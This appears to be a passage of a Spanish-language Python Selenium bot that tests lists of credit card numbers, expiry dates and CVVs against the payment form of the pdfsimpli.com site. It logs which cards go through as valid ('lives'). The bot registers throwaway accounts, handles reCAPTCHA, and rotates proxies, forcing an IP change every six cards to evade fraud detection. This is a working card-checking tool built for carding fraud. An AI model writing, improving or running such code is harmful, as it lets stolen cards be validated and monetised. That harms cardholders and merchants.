                            self.driver.switch_to.default_content()
                            return True
                    except:
                        continue
                
                self.driver.switch_to.default_content()
            except:
                self.driver.switch_to.default_content()
        
        return False

    def buscar_y_completar_nombre(self):
        """Buscar y completar campo de nombre del titular - VERSIÓN RÁPIDA"""
        try:
            nombre_aleatorio = self.generar_nombre_aleatorio()
            selectores_nombre = [
                (By.ID, "checkout_form_card_name"),
                (By.NAME, "cardName"),
            ]
            
            for selector in selectores_nombre:
                try:
                    campo_nombre = WebDriverWait(self.driver, 1).until(
                        EC.presence_of_element_located(selector)
                    )
                    campo_nombre.click()
                    campo_nombre.clear()
                    campo_nombre.send_keys(nombre_aleatorio)
                    return True
                except:
                    continue
            return False
        except Exception as e:
            print(f"❌ Error completando nombre: {e}")
            return False

    def marcar_checkbox_terminos(self):
        """Marca el checkbox de términos y condiciones - VERSIÓN RÁPIDA"""
        try:
            selectores_checkbox = [
                (By.ID, "acceptCheckboxMark"),
                (By.XPATH, "//span[@id='acceptCheckboxMark']"),
            ]
            
            checkbox = None
            for selector in selectores_checkbox:
                try:
                    checkbox = WebDriverWait(self.driver, 3).until(
                        EC.element_to_be_clickable(selector)
                    )
                    if checkbox:
                        break
                except:
                    continue
            
            if not checkbox:
                return False
            
            if self.verificar_checkbox_marcado():
                return True
            
            self.driver.execute_script("arguments[0].click();", checkbox)
            time.sleep(0.5)
            
            return self.verificar_checkbox_marcado()
            
        except Exception as e:
            print(f"❌ Error marcando checkbox: {e}")
            return False

    def verificar_checkbox_marcado(self):
        """Verificar si el checkbox está realmente marcado"""
        try:
            selectores_verificacion = [
                (By.XPATH, "//span[@id='acceptCheckboxMark' and contains(@class, 'checked')]"),
            ]
            
            for selector in selectores_verificacion:
                try:
                    elemento = WebDriverWait(self.driver, 1).until(
                        EC.presence_of_element_located(selector)
                    )
                    if elemento:
                        return True
                except:
                    continue
                
            return False
            
        except Exception:
            return False

    def hacer_clic_boton_obtener_documento(self):
        """Hace clic en el botón 'Obtener Mi Documento' - VERSIÓN RÁPIDA"""
        selectores_boton = [
            (By.ID, "btnChargeebeeSubmit"),
            (By.XPATH, "//button[@id='btnChargeebeeSubmit']"),
        ]
        
        boton = self.encontrar_elemento_por_varios_selectores(selectores_boton, timeout=8)
        
        if boton:
            try:
                if boton.is_enabled():
                    self.driver.execute_script("arguments[0].scrollIntoView({behavior: 'smooth', block: 'center'});", boton)
                    time.sleep(0.5)
                    
                    try:
                        boton.click()
                    except:
                        self.driver.execute_script("arguments[0].click();", boton)
                    
                    time.sleep(3)
                    return True
                return False
                    
            except Exception as e:
                print(f"❌ Error haciendo clic en botón: {e}")
                return False
        return False

    def proceso_con_tarjeta_rapido(self, tarjeta_actual, numero_iteracion):
        """Proceso RÁPIDO - solo cambia número de tarjeta y CVV - SIN CIERRE PREVIO DE BOTÓN CLOSE"""
        try:
            if not self.verificar_pagina_pago():
                return False

            print(f"\033[91m💳 TESTEANDO TARJETA {numero_iteracion}: {tarjeta_actual['numero']}\033[0m")
            
            # Solo completar número de tarjeta y CVV
            resultado_tarjeta = self.buscar_y_completar_campo_tarjeta_corregido(tarjeta_actual)
            if not resultado_tarjeta:
                return False
            
            resultado_cvv = self.buscar_y_completar_cvv_corregido(tarjeta_actual)
            if not resultado_cvv:
                return False
            
            resultado_boton = self.hacer_clic_boton_obtener_documento()
            if not resultado_boton:
                return False
            
            return True
            
        except Exception as e:
            print(f"❌ Error en proceso rápido: {e}")
            return False

    def proceso_con_tarjeta_completo(self, tarjeta_actual, numero_iteracion):
        """Proceso COMPLETO solo para PRIMERA tarjeta - SIN CIERRE PREVIO DE BOTÓN CLOSE"""
        try:
            if not self.verificar_pagina_pago():
                return False

            print(f"\033[91m💳 TESTEANDO TARJETA {numero_iteracion}: {tarjeta_actual['numero']}\033[0m")
            
            # Completar campos rápidamente
            self.buscar_y_completar_nombre()
            self.buscar_y_completar_fecha_corregido(tarjeta_actual)
            
            resultado_tarjeta = self.buscar_y_completar_campo_tarjeta_corregido(tarjeta_actual)
            if not resultado_tarjeta:
                return False
            
            resultado_cvv = self.buscar_y_completar_cvv_corregido(tarjeta_actual)
            if not resultado_cvv:
                return False
            
            self.marcar_checkbox_terminos()
            
            resultado_boton = self.hacer_clic_boton_obtener_documento()
            if not resultado_boton:
                return False
            
            return True
            
        except Exception as e:
            print(f"❌ Error en proceso completo: {e}")
            return False

    def buscar_y_completar_cvv_corregido(self, tarjeta_actual):
        """Buscar y completar CVV en iframe específico - VERSIÓN RÁPIDA"""
        try:
            iframes = self.driver.find_elements(By.TAG_NAME, "iframe")
            if len(iframes) > 6:
                self.driver.switch_to.frame(iframes[6])
                
                selectores_cvv = [
                    (By.XPATH, "//input[@maxlength='4' and (@id='data' or @name='Data')]"),
                ]
                
                for selector in selectores_cvv:
                    try:
                        campo_cvv = WebDriverWait(self.driver, 1).until(
                            EC.presence_of_element_located(selector)
                        )
                        
                        maxlength = campo_cvv.get_attribute('maxlength')
                        if maxlength == '4':
                            cvv = tarjeta_actual['cvv']
                            campo_cvv.click()
                            campo_cvv.clear()
                            campo_cvv.send_keys(cvv)
                            self.driver.switch_to.default_content()
                            return True
                            
                    except:
                        continue
                
                self.driver.switch_to.default_content()
            
            return self.buscar_y_completar_cvv_fallback(tarjeta_actual)
            
        except Exception as e:
            print(f"❌ Error completando CVV: {e}")
            self.driver.switch_to.default_content()
            return self.buscar_y_completar_cvv_fallback(tarjeta_actual)

    def buscar_y_completar_cvv_fallback(self, tarjeta_actual):
        """Fallback para buscar CVV en todos los iframes - VERSIÓN RÁPIDA"""
        iframes = self.driver.find_elements(By.TAG_NAME, "iframe")
        
        for i, iframe in enumerate(iframes):
            try:
                self.driver.switch_to.frame(iframe)
                
                selectores_cvv = [
                    (By.XPATH, "//input[@maxlength='4' and (@id='data' or @name='Data')]"),
                ]
                
                for selector in selectores_cvv:
                    try:
                        campo_cvv = WebDriverWait(self.driver, 0.5).until(
                            EC.presence_of_element_located(selector)
                        )
                        
                        maxlength = campo_cvv.get_attribute('maxlength')
                        if maxlength == '4':
                            cvv = tarjeta_actual['cvv']
                            campo_cvv.click()
                            campo_cvv.clear()
                            campo_cvv.send_keys(cvv)
                            self.driver.switch_to.default_content()
                            return True
                    except:
                        continue
                
                self.driver.switch_to.default_content()
            except:
                self.driver.switch_to.default_content()
        
        return False

    def buscar_y_completar_fecha_corregido(self, tarjeta_actual):
        """Buscar y completar campos de fecha de expiración - VERSIÓN RÁPIDA"""
        campos_encontrados = 0
        
        try:
            selectores_mes = [
                (By.NAME, "ccMonthExp"),
                (By.ID, "expmo"),
            ]
            
            for selector in selectores_mes:
                try:
                    select_mes = WebDriverWait(self.driver, 1).until(
                        EC.presence_of_element_located(selector)
                    )
                    select = Select(select_mes)
                    mes_valor = str(int(tarjeta_actual['mes']))
                    select.select_by_value(mes_valor)
                    campos_encontrados += 1
                    break
                except:
                    continue
        except Exception as e:
            print(f"❌ Error completando mes: {e}")
            pass
        
        try:
            selectores_anio = [
                (By.NAME, "ccYearExp"),
                (By.ID, "expyr"),
            ]
            
            for selector in selectores_anio:
                try:
                    select_anio = WebDriverWait(self.driver, 1).until(
                        EC.presence_of_element_located(selector)
                    )
                    select = Select(select_anio)
                    
                    anio_valor = tarjeta_actual['anio']
                    if len(anio_valor) == 2:
                        anio_valor = "20" + anio_valor
                    
                    select.select_by_value(anio_valor)
                    campos_encontrados += 1
                    break
                except Exception as e:
                    print(f"❌ Error completando año: {e}")
                    continue
        except Exception as e:
            print(f"❌ Error general en fecha: {e}")
            pass
        
        return campos_encontrados >= 2

    def hacer_clic_boton_continuar(self):
        """Hacer clic en el botón Continue después del registro - VERSIÓN RÁPIDA"""
        try:
            selectores_continuar = [
                (By.ID, "planPageContinueButton"),
                (By.XPATH, "//button[contains(text(), 'Continue')]"),
            ]
            
            for selector in selectores_continuar:
                try:
                    boton_continuar = WebDriverWait(self.driver, 5).until(
                        EC.element_to_be_clickable(selector)
                    )
                    if boton_continuar and boton_continuar.is_displayed():
                        self.driver.execute_script("arguments[0].scrollIntoView({block: 'center'});", boton_continuar)
                        time.sleep(0.5)
                        
                        try:
                            boton_continuar.click()
                        except:
                            self.driver.execute_script("arguments[0].click();", boton_continuar)
                        
                        time.sleep(3)
                        return True
                except:
                    continue
            
            return True
            
        except Exception as e:
            print(f"❌ Error en botón continuar: {e}")
            return False

    def manejar_registro(self, cuenta):
        """Manejar registro con cuenta específica - VERSIÓN MEJORADA CON reCAPTCHA AUTOMÁTICO"""
        try:
            self.delay_aleatorio(2, 3)
            
            if self.verificar_pagina_pago():
                return True
            
            campo_email = self.esperar_elemento(By.ID, "email", 5)
            if not campo_email:
                return False
                
            campo_password = self.esperar_elemento(By.ID, "password", 5)
            if not campo_password:
                return False
                
            email = cuenta['email']
            password = cuenta['password']
            
            campo_email.clear()
            campo_email.send_keys(email)
            self.delay_aleatorio(0.5, 1)
            
            campo_password.clear()
            campo_password.send_keys(password)
            self.delay_aleatorio(0.5, 1)
            
            boton_registro = self.esperar_elemento_clicable(By.ID, "sign-up", 5)
            if not boton_registro:
                return False
                
            if not self.hacer_clic_seguro(boton_registro, "botón de registro"):
                return False
                
            self.delay_aleatorio(3, 5)
            
            if self.verificar_error_registro():
                return False
            
            # USAR LA VERSIÓN MEJORADA DEL CAPTCHA
            if not self.esperar_y_resolver_captcha_mejorado():
                return False
            
            if self.verificar_error_registro():
                return False
            
            self.hacer_clic_boton_continuar()
            
            time.sleep(5)
            
            intentos = 0
            while intentos < 3:
                if self.verificar_pagina_pago():
                    return True
                time.sleep(2)
                intentos += 1
            
            return False
            
        except Exception as e:
            print(f"❌ Error en registro: {e}")
            return False

    def verificar_pagina_pago(self):
        """Verificar si estamos en la página de pago - VERSIÓN RÁPIDA"""
        try:
            elementos_pago = [
                (By.ID, "checkout_form_card_name"),
                (By.ID, "btnChargeebeeSubmit"),
                (By.ID, "acceptCheckboxMark"),
            ]
            
            elementos_encontrados = 0
            for elemento in elementos_pago:
                try:
                    if self.esperar_elemento(elemento[0], elemento[1], 1):
                        elementos_encontrados += 1
                except:
                    continue
            
            return elementos_encontrados >= 2
        except:
            return False

    def ejecutar_flujo_completo(self, datos_tarjeta, numero_tarjeta, cuenta):
        """Ejecutar flujo completo SOLO para PRIMERA tarjeta - VERSIÓN RÁPIDA"""
        try:
            print(f"\033[91m💳 TESTEANDO TARJETA {numero_tarjeta}: {datos_tarjeta['numero']}\033[0m")
            
            ruta_pdf = self.verificar_archivo_pdf()
            if not ruta_pdf:
                return False
                
            self.driver.get("https://pdfsimpli.com")
            self.delay_aleatorio(2, 3)
            
            pasos = [
                ("Subir PDF", lambda: self.subir_pdf(ruta_pdf)),
                ("Convertir PDF", self.hacer_clic_convert_continue),
                ("Iniciar descarga", self.hacer_clic_descarga),
                ("Registro", lambda: self.manejar_registro(cuenta)),
            ]
            
            for nombre, paso in pasos:
                resultado = paso()
                if not resultado:
                    return False
            
            if not self.verificar_pagina_pago():
                return False
            
            if self.proceso_con_tarjeta_completo(datos_tarjeta, numero_tarjeta):
                return self.verificar_resultado_tarjeta(numero_tarjeta, datos_tarjeta)
            else:
                return False
                
        except Exception as e:
            print(f"❌ Error en flujo completo: {e}")
            return False

    def ejecutar_flujo_tarjeta_rapido(self, datos_tarjeta, numero_tarjeta):
        """Ejecutar flujo rápido para tarjetas posteriores - VERSIÓN RÁPIDA"""
        try:
            if not self.verificar_pagina_pago():
                self.driver.refresh()
                time.sleep(3)
                
                if not self.verificar_pagina_pago():
                    return False
            
            if self.proceso_con_tarjeta_rapido(datos_tarjeta, numero_tarjeta):
                resultado = self.verificar_resultado_tarjeta(numero_tarjeta, datos_tarjeta)
                
                if not resultado:
                    self.limpiar_pagina_despues_de_error()
                
                return resultado
            else:
                return False
                
        except Exception as e:
            print(f"❌ Error en flujo rápido: {e}")
            return False

    def leer_tarjetas(self):
        """Leer tarjetas desde archivo"""
        try:
            if not os.path.exists(self.archivo_tarjetas):
                self.crear_archivo_ejemplo()
                print("📝 Archivo de tarjetas creado con ejemplo")
                
            tarjetas = []
            with open(self.archivo_tarjetas, 'r', encoding='utf-8') as f:
                for linea in f:
                    linea = linea.strip()
                    if linea and not linea.startswith('#'):
                        partes = linea.split('|')
                        if len(partes) == 4:
                            tarjetas.append({
                                'numero': partes[0].strip(),
                                'mes': partes[1].strip(),
                                'anio': partes[2].strip(),
                                'cvv': partes[3].strip()
                            })
            
            print(f"📥 Tarjetas cargadas: {len(tarjetas)}")
            return tarjetas
            
        except Exception as e:
            print(f"❌ Error leyendo tarjetas: {e}")
            return []

    def crear_archivo_ejemplo(self):
        """Crear archivo de ejemplo"""
        try:
            with open(self.archivo_tarjetas, 'w', encoding='utf-8') as f:
                f.write("# Formato: numero|mes|año|cvv\n")
                f.write("5124013001057531|03|2030|275\n")
                f.write("4111111111111111|12|2025|123\n")
            print("📝 Archivo de ejemplo creado: tarjetas.txt")
        except Exception as e:
            print(f"❌ Error creando archivo ejemplo: {e}")
            pass

    def ejecutar_proceso_completo(self):
        """Ejecutar el proceso completo optimizado - VERSIÓN CORREGIDA"""
        try:
            print("🔍 Verificando archivos...")
            print(f"📁 Ruta de archivos: {self.ruta_descargas}")
            
            # Verificar que la carpeta downloads existe
            if not os.path.exists(self.ruta_descargas):
                print(f"❌ No existe la carpeta: {self.ruta_descargas}")
                print("💡 Ejecuta: termux-setup-storage")
                return
            
            tarjetas = self.leer_tarjetas()
            
            if not tarjetas:
                print("❌ No hay tarjetas para procesar")
                return

            print(f"\n🎯 Procesando {len(tarjetas)} tarjetas - MODO ULTRA RÁPIDO")
            print("📁 TODOS LOS ARCHIVOS EN CARPETA DOWNLOADS")
            print("🔴 BOTÓN CLOSE: Se cierra DESPUÉS de cada tarjeta inválida (CORREGIDO)")
            print("⏰ VERIFICACIÓN: 10 segundos para detectar resultado")
            print("🎯 TARJETA VÁLIDA SI: URL cambia a /confirmation O aparece Payment successful")
            print("🤖 reCAPTCHA: Automático cuando es posible, manual cuando es necesario")
            
            cuenta_actual = self.obtener_proxima_cuenta()
            if not cuenta_actual:
                print("❌ No hay cuentas disponibles")
                return
            
            proxy = self.obtener_proxy_aleatorio()
            if proxy and self.configurar_navegador_con_proxy(proxy):
                self.proxy_actual = proxy
                print(f"🔌 Navegador configurado con proxy: {proxy}")
            else:
                if not self.configurar_navegador_sin_proxy():
                    print("❌ No se pudo configurar el navegador")
                    return
                else:
                    print("🔌 Navegador configurado sin proxy")

            ip_actual = self.obtener_ip_actual()
            if ip_actual:
                print(f"🌐 IP actual: {ip_actual}")
            else:
                print("⚠️ No se pudo obtener la IP actual")

            tarjetas_procesadas = 0
            tarjetas_validas = 0
            cuentas_usadas_en_esta_ip = 0
            ip_anterior = self.ip_actual
            
            for i, tarjeta in enumerate(tarjetas, 1):
                print(f"\n💳 {i}/{len(tarjetas)} - Cuenta: {cuenta_actual['email'][:15]}...")
                
                # CAMBIO FORZADO DE IP CADA 6 TARJETAS
                if (i-1) > 0 and (i-1) % 6 == 0:
                    print("🔄 Cambio forzado de IP cada 6 tarjetas...")
                    resultado = self.forzar_cambio_ip_cada_6_tarjetas(ip_anterior, cuenta_actual, cuentas_usadas_en_esta_ip)
                    if resultado[0]:
                        cuenta_actual, cuentas_usadas_en_esta_ip, ip_anterior = resultado
                    else:
                        print("❌ No se pudo cambiar la IP, terminando proceso")
                        break
                
                # Cambiar de cuenta si es necesario
                if cuenta_actual.get('tarjetas_procesadas', 0) >= self.max_tarjetas_por_cuenta:
                    cuentas_usadas_en_esta_ip += 1
                    
                    if cuentas_usadas_en_esta_ip >= 3:
                        nueva_cuenta = self.cambiar_cuenta_con_verificacion_ip()
                        if nueva_cuenta:
                            cuenta_actual = nueva_cuenta
                            cuentas_usadas_en_esta_ip = 1
                            ip_anterior = self.ip_actual
                        else:
                            break
                    else:
                        nueva_cuenta = self.cambiar_cuenta_sin_cambiar_ip()
                        if nueva_cuenta:
                            cuenta_actual = nueva_cuenta
                        else:
                            break
            
                if cuenta_actual.get('tarjetas_procesadas', 0) == 0:
                    exito = self.ejecutar_flujo_completo(tarjeta, i, cuenta_actual)
                else:
                    exito = self.ejecutar_flujo_tarjeta_rapido(tarjeta, i)
                
                self.eliminar_tarjeta_del_archivo(tarjeta)
                
                if exito:
                    self.marcar_cuenta_usada(exito=True)
                    tarjetas_procesadas += 1
                    tarjetas_validas += 1
                    print(f"\033[92m✅ TARJETA VÁLIDA {i}: {tarjeta['numero']}\033[0m")
                    
                    # 🔥 CORRECCIÓN CRÍTICA: CUANDO LA TARJETA ES VÁLIDA, CREAR NUEVA CUENTA INMEDIATAMENTE
                    print("🔄 Creando nueva cuenta para la siguiente tarjeta...")
                    nueva_cuenta = self.cambiar_cuenta_con_verificacion_ip()
                    if nueva_cuenta:
                        cuenta_actual = nueva_cuenta
                        cuentas_usadas_en_esta_ip = 1
                        ip_anterior = self.ip_actual
                        print(f"✅ Nueva cuenta creada: {cuenta_actual['email'][:15]}...")
                    else:
                        print("❌ No se pudo crear nueva cuenta, continuando con cuenta actual")
                    
                else:
                    self.marcar_cuenta_usada(exito=False)
                    print(f"\033[91m❌ TARJETA INVÁLIDA {i}: {tarjeta['numero']}\033[0m")
                    # El botón Close se cierra automáticamente en verificar_resultado_tarjeta cuando la tarjeta es inválida
                
                # ESPERA MÍNIMA ENTRE TARJETAS
                if i < len(tarjetas):
                    time.sleep(0.5)
        
            print(f"\n🎉 PROCESO COMPLETADO - VÁLIDAS: {tarjetas_validas}/{len(tarjetas)}")
            print(f"💾 Tarjetas válidas guardadas en: {self.archivo_lives}")
                
        except Exception as e:
            print(f"💥 ERROR: {e}")
            traceback.print_exc()
        finally:
            if self.driver:
                print("🔚 Cerrando navegador...")
                self.driver.quit()

# EJECUCIÓN PRINCIPAL
if __name__ == "__main__":
    print("🤖 BOT PDF SIMPLI - VERSIÓN TERMUX CON ARCHIVOS EN DOWNLOADS")
    print("📁 TODOS LOS ARCHIVOS EN: /storage/downloads/")
    print("🔴 BOTÓN CLOSE: Se cierra DESPUÉS de cada tarjeta inválida")
    print("⏰ VERIFICACIÓN: 10 segundos para detectar resultado")
    print("🎯 TARJETA VÁLIDA SI: URL cambia a /confirmation O aparece Payment successful")
    print("🤖 reCAPTCHA: Automático cuando es posible, manual cuando es necesario")
    
    # Verificar que Chromium esté instalado en Termux
    try:
        import subprocess
        result = subprocess.run(['which', 'chromium'], capture_output=True, text=True)
        if result.returncode != 0:
            print("❌ Chromium no encontrado. Ejecuta: pkg install chromium")
            exit(1)
        
        # Verificar chromedriver
        result2 = subprocess.run(['which', 'chromedriver'], capture_output=True, text=True)
        if result2.returncode != 0:
            print("❌ Chromedriver no encontrado. Asegúrate de tenerlo instalado.")
            exit(1)
            
        print("✅ Chromium y chromedriver encontrados correctamente")
        
    except Exception as e:
        print(f"⚠️ Error verificando dependencias: {e}")
    
    bot = BotPDFSimpli()
    bot.ejecutar_proceso_completo()
    
    input("\n🎯 Presiona ENTER para salir...")